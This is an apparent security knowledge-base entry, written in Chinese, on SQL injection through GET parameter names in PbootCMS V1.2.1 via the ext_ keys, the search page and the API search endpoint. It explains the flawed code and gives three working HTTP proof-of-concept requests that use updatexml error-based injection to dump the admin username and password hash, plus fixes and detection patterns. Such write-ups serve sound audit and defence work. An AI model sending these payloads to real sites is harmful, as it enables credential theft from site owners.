---
id: web-generic-sqli-pbootcms-get-key-where-ext-search-injection
title: PbootCMS 前台 GET 参数名注入：ext_ 前缀键、搜索与 api search 把 $_GET 键名未过滤拼进 WHERE，值被转义键不转义，updatexml 报错回显管理员哈希
type: scenario
domain: web
path: web/generic/sqli
technique: pbootcms-get-key-where-array-injection
tags:
- sqli
- php
- pbootcms
- cms
- where
- key-injection
- error-based
- updatexml
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1387
  verified_at: '2026-12-19T13:23:38+08:00'
  notes: 已对照原文及截图核对：ext_ 前缀键、搜索页与 api cms/search 的 $_GET 键名进 WHERE、%3D/%23 编码与 /**/ 替换空格、updatexml 报错回显管理员哈希与原文一致；与同文 INSERT 键名注入卡属不同 sink 非重复；原文版本 PbootCMS-V1.2.1 为审计测试版本，未声明受影响区间，未设 affected_versions。
url: /docs/web/generic/sqli/web-generic-sqli-pbootcms-get-key-where-ext-search-injection/
draft: false
kb_aliases:
- PbootCMS 首页 ext_ 注入
- PbootCMS 搜索框注入
- PbootCMS api search 注入
- PbootCMS 参数名注入
- PbootCMS GET 键名注入 WHERE
- parserSearchLabel 注入
- parserSpecifyListLabel 注入
---

## 一句话结论

PbootCMS（原文审计/实测 V1.2.1）有三处把整个 `$_GET` 的键名直接当 WHERE 条件左值：首页列表解析 `ext_` 前缀键（`ParserController::parserSpecifyListLabel`）、搜索页 `SearchController::parserSearchLabel`、API `CmsController::search`；数组 `$where2[$key] = 值` 交给 `getList()` 后由字符串拼接生成 `AND(键 like '%值%')`，值经 `get()` 转义而键名原样进入 SQL，攻击者把 payload 写进 URL 参数名（`=` 用 `%3D` 编码、`%23` 代替 `#`、空格被转成 `_` 时用 `/**/`）即可用 `updatexml` 报错注入读 `ay_user` 的 username:password。

## 原理

- **共同模式**：三个入口都是 `foreach ($_GET as $key => $value) { $where2[$key] = get($key); }`（或 `get($key,'vars')`），只改值不校验键；`getList($scode,$num,$order,$where1,$where2)` 底层是字符串拼接，键名直接放在 `列名 like '值'` 的列名位置，没有引号/反引号包裹或字段白名单。
- **入口 1 首页 `ext_` 键**：`apps/home/controller/ParserController.php::index()` → `parserAfter()` → `parserSpecifyListLabel($content)`：
  `foreach ($_GET as $key => $value) { if (substr($key, 0, 4) == 'ext_') { $where2[$key] = get($key); } }`，随后 `getList(..., $where2)` / `getSpecifyList(..., $where2)`。请求 `/index.php/Index?ext_price%3D1/**/and/**/updatexml(...);%23=123`（`%3D` 让 `ext_price=1` 留在键里，`#` 编码为 `%23`；PHP 只在第一个字面 `=` 处切键值），拼出的 SQL 中为 `AND(ext_price=1/**/and/**/updatexml(1,concat(0x7e,(SELECT/**/distinct/**/concat(0x23,username,0x3a,password,0x23)/**/FROM/**/ay_user/**/limit/**/0,1),0x7e),1));# like '%123%')`——`#` 注释掉后面的 `like '%123%')` 与剩余部分。
- **入口 2 搜索页任意见键**：`apps/home/controller/SearchController.php::index()` → `parserSearchLabel($content)`：
  `foreach ($_GET as $key => $value) { if (! ! $value = get($key, 'vars')) { $where2[$key] = $value; } }`，随后 `getList(..., $where2, $fuzzy)`。请求 `/index.php/Search/index?keyword=aaaa&updatexml(1,concat(0x7e,(SELECT/**/distinct/**/concat(0x23,username,0x3a,password,0x23)/**/FROM/**/ay_user/**/limit/**/0,1),0x7e),1));%23=123`，拼出的 SQL 为 `WHERE(a.acode='cn' AND a.status=1 AND d.type=2) AND(title like '%aaaa%' AND updatexml(...));# like '%123%')`。
- **入口 3 api `/api.php/cms/search`**：`apps/api/controller/CmsController.php::search()` 同样的 `foreach ($_GET ...) $where[$key] = get($key,'vars')` 后 `$this->model->getList($acode,$scode,$num,$order,$where,$fuzzy)`。请求 `api.php/cms/search?1%3D1)and(updatexml(1,concat(0x7e,(SELECT...)),1))--=1`，必须带非空 POST 体（原文：`11=11`）才能进入流程；且 API 需后台开启并关闭强制认证或持有 appid/secret。
- **为什么能回显**：PbootCMS 把 SQL 错误与完整语句输出到页面：`执行SQL发生错误！错误：XPATH syntax error: '~#admin:14e1b600b1fd579f47433b88' 语句：SELECT ...`，所以 updatexml 子查询里的 `concat(0x23,username,0x3a,password,0x23) FROM ay_user limit 0,1` 直接回显管理员账号与密码哈希。
- **转义边界**：`get()` 对 `$value` 做 escape/过滤，但 `$key` 不经过任何过滤；空格被系统替换成 `_`，所以 SQL 片段里用 `/**/` 代替空格。

## 触发条件

- 目标为 PbootCMS（原文 V1.2.1 源码审计与本地实测），前台首页/搜索页可访问（默认开启）；
- 首页 `ext_` 入口要求页面模板走 `parserSpecifyListLabel`/`parserAfter` 的列表解析（默认首页模板）；
- 搜索入口要求存在可搜索的内容模型（`ay_content` 有数据模型 type=2）；
- API 入口需后台开启 API 且 `API 强制认证` 禁用（或持有 api_appid/api_secret），且请求必须带 POST 体；
- URL 参数名可包含 `=`（`%3D` 编码）等字符，PHP 对参数名解码后不做限制；注释按 SQLite/MySQL 习惯用 `#`（`%23`）。

## 利用步骤

1. 抓正常页面确认参数解码规则：`%3D` → 键内 `=`，`%23` → `#`，payload 中空格因会被转 `_` 而全部用 `/**/`。
2. 首页入口构造 `ext_` 前缀的参数名；搜索入口直接用一个含 payload 的参数名；api search 在 URL 里塞 `?1%3D1)and(updatexml(...))--=1` 并带空 POST。
3. 从 `XPATH syntax error` 读回显，改子查询读 `ay_user`（username/password）或其它库表。
4. api 版本语句以 JSON 返回同样内容。

## PoC

```http
GET /index.php/Index?ext_price%3D1/**/and/**/updatexml(1,concat(0x7e,(SELECT/**/distinct/**/concat(0x23,username,0x3a,password,0x23)/**/FROM/**/ay_user/**/limit/**/0,1),0x7e),1));%23=123 HTTP/1.1
```

```http
GET /index.php/Search/index?keyword=aaaa&updatexml(1,concat(0x7e,(SELECT/**/distinct/**/concat(0x23,username,0x3a,password,0x23)/**/FROM/**/ay_user/**/limit/**/0,1),0x7e),1));%23=123 HTTP/1.1
```

```http
POST /api.php/cms/search?1%3D1)and(updatexml(1,concat(0x7e,(SELECT/**/distinct/**/concat(0x23,username,0x3a,password,0x23)/**/FROM/**/ay_user/**/limit/**/0,1),0x7e),1))--=1 HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

11=11
```

回显（截图）：`执行SQL发生错误！错误：XPATH syntax error: '~#admin:14e1b600b1fd579f47433b88...' 语句：SELECT ... AND(ext_price=1/**/and/**/updatexml(...));# like '%123%') ...`

## 变体与关联

- 同一 PbootCMS 的 INSERT 键名注入：[[web-generic-sqli-pbootcms-insert-array-key-column-injection]]（留言/自定义表单/api addmsg、addform 的二维数组键进 INSERT 列名）。
- 同类“GET/数组键名进 WHERE”卡：[[web-generic-sqli-zzzcms-sms-list-db-delete-nested-array-key]]（嵌套数组键进 DELETE WHERE）、[[web-generic-sqli-thinkphp3-parsewhere-special-key-injection]]（框架特殊键 `_string`/`_complex`）、[[web-generic-sqli-pbootcms-tag-list-filter-union-admin-hash]]（同 CMS 不同版本/模板 filter 左值 UNION）。

## 检测与防御

- 修：WHERE 条件只接受白名单字段名（如 `ext_` 只允许映射到预定义列），不要把 `$_GET` 的键名当列名；`get()` 同样要校验键名；查询构造器使用绑定参数和标识符白名单。
- 关：关闭页面 SQL 报错回显（统一错误页）；生产不需要时关闭 API。
- 检测：URL 参数名含 `/**/`、`updatexml`、`%3D`、`%23`、`--`；响应出现 `XPATH syntax error`、`执行SQL发生错误`。
